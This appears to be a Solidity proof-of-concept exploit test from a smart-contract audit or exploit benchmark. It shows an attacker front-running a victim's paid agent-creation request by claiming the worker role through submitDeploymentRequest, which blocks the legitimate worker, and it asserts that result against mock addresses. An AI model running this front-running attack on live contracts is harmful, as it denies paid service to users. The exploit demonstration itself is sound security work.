// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L11_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);
    address constant WORKER = address(0xCAFE);

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPaidRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(VICTIM);
        req = blueprint.createAgentWithToken(pid, "proposal", address(0), "https://x", address(mockToken));
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayments();

        // Request A: legitimate worker claim succeeds before the attack
        bytes32 pidA = keccak256("projectA");
        bytes32 reqA = _createPaidRequest(pidA);
        bytes memory dataA = abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidA, reqA);
        vm.prank(WORKER);
        bool okBefore = _probe("workerClaim", address(blueprint), dataA);

        // Request B: victim paid; attacker grabs the worker role
        bytes32 pidB = keccak256("projectB");
        bytes32 reqB = _createPaidRequest(pidB);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // Fresh legitimate worker claim on request B now reverts
        bytes memory dataB = abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidB, reqB);
        vm.prank(WORKER);
        bool okAfter = _probe("workerClaim", address(blueprint), dataB);

        assertTrue(okBefore, "legit worker claim should succeed before attack");
        assertFalse(okAfter, "legit worker claim blocked after attacker claim");
    }
}
